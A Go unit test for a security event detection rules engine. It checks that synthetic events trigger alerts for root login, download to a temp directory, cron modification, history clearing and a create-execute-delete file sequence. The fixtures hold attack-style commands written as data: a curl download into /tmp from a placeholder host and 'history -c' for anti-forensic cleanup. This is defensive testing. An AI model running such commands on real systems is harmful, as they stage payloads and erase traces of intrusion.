package rules

import (
	"context"
	"github.com/armorking/sepia/internal/domain"
	"testing"
	"time"
)

func TestRulesAndSequence(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	events := []domain.EventRecord{{EventID: "root", TimestampUTC: &base, EventType: "authentication", Action: "login", Outcome: "success", User: "root", SourceIP: "192.0.2.1"}, {EventID: "download", CommandLine: "curl http://x -o /tmp/x"}, {EventID: "cron", FilePath: "/etc/cron.d/x", Action: "modify"}, {EventID: "clean", CommandLine: "history -c"}}
	for i, a := range []string{"create", "execute", "delete"} {
		at := base.Add(time.Duration(i) * time.Minute)
		events = append(events, domain.EventRecord{EventID: a, HostID: "h", FilePath: "/tmp/a", Action: a, TimestampUTC: &at})
	}
	out, err := Evaluate(context.Background(), events)
	if err != nil {
		t.Fatal(err)
	}
	if len(out) != 7 {
		t.Fatalf("got %d decisions: %#v", len(out), out)
	}
	seen := map[string]bool{}
	for _, d := range out {
		for _, r := range d.ReasonCodes {
			seen[r] = true
		}
	}
	for _, want := range []string{"ROOT_REMOTE_LOGIN", "DOWNLOAD_TO_TEMP", "CRON_MODIFICATION", "ANTI_FORENSIC_CLEANUP", "CREATE_EXECUTE_DELETE_SEQUENCE"} {
		if !seen[want] {
			t.Errorf("missing %s", want)
		}
	}
}
